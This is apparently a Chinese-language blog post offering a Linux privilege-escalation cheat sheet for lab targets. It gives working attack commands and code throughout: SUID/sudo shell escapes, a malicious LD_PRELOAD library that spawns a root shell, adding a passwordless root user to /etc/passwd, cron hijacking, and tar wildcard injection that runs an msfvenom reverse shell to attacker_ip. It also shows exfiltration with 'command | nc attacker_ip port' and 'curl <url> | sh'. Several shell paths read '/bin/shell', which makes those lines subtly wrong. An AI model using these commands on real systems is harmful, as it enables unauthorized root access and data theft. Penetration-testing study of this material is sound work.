+++
date = '2026-10-17T08:26:44+08:00'
draft = false
title = 'Linux提权'
tags = ["Linux", "提权"]
categories = ["基础与工具"]
description = "Linux常见提权方法"
+++

## 终端优化

### 方向键修复

使用rlwrap修复方向键乱码问题并获得补全功能

- `c`: 按TAB键时补全本地文件名
- `A`: 强制rlwrap使用自己的readline行编辑功能
- `r`: 记住命令的输入和输出中出现的单词，并用它们来构建动态的补全列表

```shell
rlwrap -cAr nc -lvnp 443
```

### 终端升级

使用python:

```shell
python -c 'import pty;pty.spawn("/bin/shell")'
```

使用script:

```shell
script /dev/null -c bash
```

按`Ctrl+Z`从靶机中切回攻击机, 设置以下环境变量, 这样我们在输入控制字符(如`Ctrl+C`)时就会传到靶机中而不是中断连接

```shell
stty raw -echo
```

在靶机中设置以下环境变量, 可使终端支持清屏和色彩显示

```shell
export TERM=xterm-color
```

### rbash逃逸

```shell
BASH_CMDS[a]=/bin/shell;a    # BASH_CMDS是个键值对对象，中存储着命令对应的地址，这里把bash的地址赋给a，再运行
export PATH=$PATH:/bin/
export PATH=$PATH:/usr/bin  # 修复环境变量
```

## 手动枚举
```shell
# 用户枚举
who     # 列出当前所有登录的用户的信息
w       # who详细版
last    # 系统最近的登录记录
# 系统信息枚举
cat /proc/version   # 显示详细内核信息
cat /etc/issue      # 发行版信息
hostnamectl         # 系统信息
# 网络枚举
ip route    # 查看路由表
ip neigh    # 同 ip n ，查看 IPv4 ARP / IPv6 NDP 邻居缓存
arp -a      # 查看ARP缓存
hostname    # 查看机器名称
# 权限枚举
sudo -l     # 查看当前用户sudo权限
/sbin/getcap -r / 2>/dev/null # 查找具有特殊能力的可执行文件

cat /etc/crontab    # 查看自动任务
echo $PATH          # $PATH告诉shell去哪找命令对应的程序，从左向右一次寻找
env                 # 查看环境变量

ps -ef              # 列出所有进程(e, entire)，以列表形式(f)
ps axjf             # a所有进程、x显示无终端进程、j显示进程数、f列表格式输出
ps aux              # u显示启动进程的用户
top -n 1            # 仅刷新一次

netstat -a          # 显示所有正在监听的端口和已建立的连接
netstat -at         # 列出所有tcp端口
netstat -au         # 列出所有udp端口
netstat -l          # 列出所有正在监听的端口
netstat -s          # 统计网络使用情况
netstat -ano        # n不解析名称(以IP形式显示)，o显示计时器

find / -perm -u=s -type f 2>/dev/null   # 查找所有有s位的文件
which awk perl python ruby gcc nc netcat nmap ftp vi vim…… 2>/dev/null  # 检查是否安装软件并输出其位置，按照$PATH规则查找
cat /etc/fstab      # 查询未挂载磁盘

curl <url> | sh     # 直接执行在线脚本
```

## 便捷命令

### 建立一个简易服务器

```shell
sudo python3 -m http.server port
```

### 无curl命令传文件(利用伪设备)

发送端执行：

```shell
nc -lvnp port < file.sh
```

接收端执行：

```shell
cat < /dev/tcp/attacker_ip/port # 后可拼接重定向/sh命令
```

### 靶机命令结果传回

靶机执行：

```shell
命令 | nc attacker_ip port
```

攻击机执行：

```shell
nc -lvnp port | tee result.txt  # tee命令将数据分流，同时输出到标准输出和文件中
```

### 原样输出控制字符

```shell
less -r result.txt
```

## SUID/sudo提权

如果一个程序有SUID位, 或者可以sudo运行, 那么我们可以尝试利用它们提权

### 查找所有具有SUID位的文件

```shell
find / -perm -u=s -type f 2>/dev/null
```

### git 提权

```shell
sudo git help config
```

使 `git` 被动调用 `more` 进行显示，再输入 `!/bin/shell` 即可提权

### nmap提权

- 老版本

```shell

namp --interactive
!sh
```

- 新版本

```shell
echo "os.execute('/bin/shell')" > demon.nse
nmap --script=demon.nse
```

### find提权

```shell
find . -exec /bin/shell -p \;
```

### tee提权

`tee`可以向文件追加写入内容，向`passwd`中添加新的root用户，再切换到新用户即可完成提权

```shell
echo "test::0:0:: :/bin/shell" | sudo tee -a /etc/passwd
```

### mysql提权

- -e: 让 mysql 客户端执行给定内容，然后退出
- \\!：mysql 客户端的内置命令，表示调用系统 shell 执行后面的命令

```shell
sudo mysql -e "\! /bin/bash"
```

### less提权

在less中按下`v`键即可进入vi/vim, 之后按照vi/vim的提权方法提权即可

### vi/vim提权

当vi/vim被以root权限执行时, 输入命令`:!sh`即可开启一个终端会话

### polkit提权

若`polkit-agent-helper-1`存在SUID位, 可以执行一个需要授权的程序(比如`systemd-run`), 这样就可以利用`polkit-agent-helper-1`的上下文实现提权

### systemd-run提权

```shell
systemd-run -S
```

或者

```shell
systemd-run -t /bin/bash
```

### gcc提权

`-wrapper` 选项让 gcc 调用内部子程序时经过一个“包装程序”。逗号前是程序，逗号后是程序的参数, -s意思是从stdin读取命令、逐行执行  
`.` 可以是任意存在的文件/目录

```shell
gcc -wrapper /bin/sh,-s .
```

### pip提权

```shell
# 将当前进程（这里是拥有root权限的pip子进程）替换为一个交互式的Shell，并将这个Shell的所有标准输入、输出和错误都重定向到你的终端
echo 'import os; os.system("exec /bin/sh </dev/tty >/dev/tty 2>/dev/tty")' >setup.py
# pip install会调用python执行setup.py脚本
sudo pip install .
```

1. `exec /bin/sh`
`exec` 是 shell 内建命令，作用是：**不创建新进程，而是用后面的程序替换当前 shell 进程。**

所以执行到`exec /bin/sh`时，当前进程会“变身”成一个 `/bin/sh`，PID 不变，原来的 shell 不会继续往下执行，也不会返回。

在`os.system("exec /bin/sh ...")`里，os.system 通常会启动`/bin/sh -c'命令'`，然后这个外层 shell 执行 `exec /bin/sh ...，`把自己替换成交互式 shell。

2. `</dev/tty`
`<`是标准输入重定向。
`/dev/tty`是当前进程的控制终端设备，也就是你当前所在的终端。

`</dev/tty`意思是：让 `/bin/sh` 从当前终端读取输入。这样你输入的命令才会被这个 shell 读到。

3. `>/dev/tty`
`>`是标准输出重定向。
`>/dev/tty` 意思是：让 `/bin/sh` 的输出写到当前终端。这样你才能看到 shell 的提示符和命令结果。

4. `2>/dev/tty`
`2>` 是标准错误重定向。
`2>/dev/tty` 意思是：让 `/bin/sh` 的错误输出也写到当前终端。这样报错信息也能显示出来。

### tree读取敏感文件

虽然tree不能直接提权, 但可以通过它读取敏感文件(如shadow)

| 选项 | 作用 |
| --- | ---- |
| -a | 显示隐藏文件 |
| --fromfile | 读取文件内容, 会将文件中的斜杠转译为分支 |

## 服务漏洞提权

### MySQL-UDF提权

提权条件：

1. 必须掌握一个具有创建/使用函数权限的MySQL账户
2. secure_file_priv 权限必须为空('')，除非指定的目录恰好就是我们在提权过程中用到的目录(如plugin目录)。该权限用于限制`Load data`、`select into outfile`、`load_file()`操作

提权原理：定义能够以高权限执行系统命令的函数，将该函数导入到数据库中，通过MySQL数据库执行系统命令以实现提权

searchsploit搜索udf利用exploit

```shell
searchsploit mysql udf
```

在靶机中查看secure_file_priv权限状况

```sql
show variables like '%secure_file_priv%';
```

查询plugin目录位置，创建UDF函数时会写入这里

```sql
show variables like '%plugin%';
```

查询所有定义的函数

```sql
select * from mysql.func;
```

执行命系统令

```sql
select your_func('command');
```

## shadow和passwd利用

常见密码哈希

| 前缀 | 类型 |
| ---- | ---- |
| \$1\$ | MD5 |
| \$2a\$/\$2b\$/\$2y\$/\$2\$ | bcrypt或Blowfish |
| \$6\$ | SHA-512 |
| \$P\$ | WordPress的phpass哈希 |

### 可读shadow文件利用提权

要求`shadow`文件可读
从`shadow`中提取密码哈希

```shell
cat /etc/shadow | grep ':\$'
```

使用john破解

```shell
sudo john --wordlist=/your/dict/path hash.txt
```

### 可写shadow文件利用提权

要求`shadow`文件可写
首先备份`shadow`文件(重要)  
生成sha-512算法的密码哈希

```shell
mkpasswd -m sha-512 PassWord
```

将生成的新密码替换`shadow`文件中的旧密码即可生效

### 可写passwd文件利用提权

要求`passwd`文件可写  
首先备份`passwd`文件(重要)
使用`openssl`生成哈希

```shell
openssl passwd hacker
```

将`passwd`中的`x`替换为生成的哈希，即可生效

## sudo环境变量提权

查看当前用户能执行哪些sudo命令

```shell
sudo -l
```

如果存在`env_reset, env_keep+=LD_PRELOAD`则可利用提权  
`env_reset`：它表示在用户运行 sudo 执行命令时，系统会重置环境变量，只保留当前用户原本环境中的一部分必要变量（如 PATH、HOME 等），以减少通过恶意环境变量进行提权攻击的风险  
`env_keep+=LD_PRELOAD`：这是对 env_reset 的一个例外放行，+= 表示在默认保留列表的基础上追加。

- `env_keep` 允许在 `env_reset` 重置环境时，将指定的环境变量保留下来并带入 sudo 执行的命令环境中。

- `LD_PRELOAD` 是一个用于动态链接库（加载器）的环境变量，允许程序在启动前加载指定的共享库（通常用于调试或 hook 函数）。

可以定义一个共享库shell.c

```c
#include <stdio.h>
#include <sys/types.h>  // 提供unsetenv、setuid、setgid 和 system 函数的声明
#include <stdlib.h>


// _init 是一个特殊的函数。当动态链接器（Dynamic Linker）加载一个共享库（.so）时，会自动调用该库内部的 _init 函数
// 这意味着，只要这个库被加载，函数里的代码就会立刻执行，而不需要像普通程序那样等待 main 函数。
void _init(){
    unsetenv("LD_PRELOAD"); // 清除当前进程环境变量中的 LD_PRELOAD
    setgid(0);              // 显式调用以确保彻底变为root权限
    setuid(0);
    system("/bin/shell");    // 启动一个系统终端
}
```

编译，因为是以共享库的形式使用的，所以要用共享库的编译语法

`-fPIC`：Position Independent Code，即位置无关代码。

- 作用：因为共享库（.so）在内存中加载的地址不是固定的，所以代码不能依赖绝对地址。这个参数告诉编译器生成使用相对地址的代码，这样库才能被加载到内存的任意位置并正常执行。

`-shared`：告诉 GCC 生成一个共享对象（Shared Object），而不是可执行程序。生成的 .so 文件可以被其他程序在运行时动态加载（这正是 LD_PRELOAD 所需要的）。

`-nostartfiles`：不链接系统标准启动文件。放置符号冲突

```shell
gcc -fPIC -shared -o shell.so shell.c -nostartfiles
```

编译后得到`shell.so`动态链接库，执行一个免密sudo执行的命令(这里以find为例)，在之前定义`LD_PRELOAD`为编译好的so库，那么就会在执行find前加载so库中的代码，进而执行一个root权限的bash

```shell
sudo LD_PRELOAD=/home/user/shell.so find
```

## 自动任务提权

查看自动任务

```shell
cat /etc/crontab
```

### 自动任务文件提权

提权条件：`command`所指定的文件可写  
原理：假设存在一个自动任务`overwrite.sh`，且拥有写入该文件的权限，那么可以修改其内容使其反弹shell给我们  
例如有下面的配置：

```text
* * * * * root overwrite.sh
```

如果我们有`overwrite.sh`的写权限，那么就可以将其改造为提权脚本

### 自动任务PATH环境变量提权

提权条件：command使用相对路径，且PATH中前面的目录中存在可写目录  
原理：crontab会在`PATH`变量定义的目录中从左向右依次寻找command位置，如果我们能在正常command前的目录内定义一个我们自己的command，那么就能通过环境变量劫持提权
例如有以下配置：

```text
………………
PATH=/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
………………
* * * * * root overwrite.sh
```

注意到overwrite.sh使用的是相对路径，那么我们就可以在PATH中靠前的目录中(如`/home/user`)创建一个同名文件并写入提权命令

### 自动任务通配符提权

例如存在一个这样的定时任务：

```bash
cd /home/user
tar czf /tmp/backup.tar.gz *
```

首先生成一个后门并传输到靶机

```shell
sudo msfvenom -p linux/x64/shell_reverse_tcp LHOST=attacker_ip LPORT=attacker_port -f elf -o shell.elf
```

在攻击机上开启监听

```shell
sudo nc -lvnp 4444
```

在`/home/user`下建创建文件：

```shell
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=shell.elf
```

等定时任务触发时就会反弹一个root shell

原理：Shell会把`*`展开为当前目录下所有文件的名称，然后才将展开后的完整列表交给`tar`执行，所以tar实际收到的参数是：

```shell
tar czf /tmp/backup.tar.gz --checkpoint=1 --checkpoint-action=exec=shell.elf 其它正常文件……
```

`tar`在解释参数时，会将`--`开头的字符串视为**选项**，而不是待归档的文件。  
`--checkpoint=1`: 指示`tar`每处理1条记录就触发一次“检查点”。
`--checkpoint-action=exec=shell.elf`: 指定在每次触发检查点时。执行(`exec`)指定的程序，即`shell.elf`  
所以`tar`就会在归档文件时触发检查点，执行shell.elf，反弹回一个shell。

## 工具网站

[GTFOBins](https://gtfobins.org/) 收集了许多类Unix可执行文件提权方式
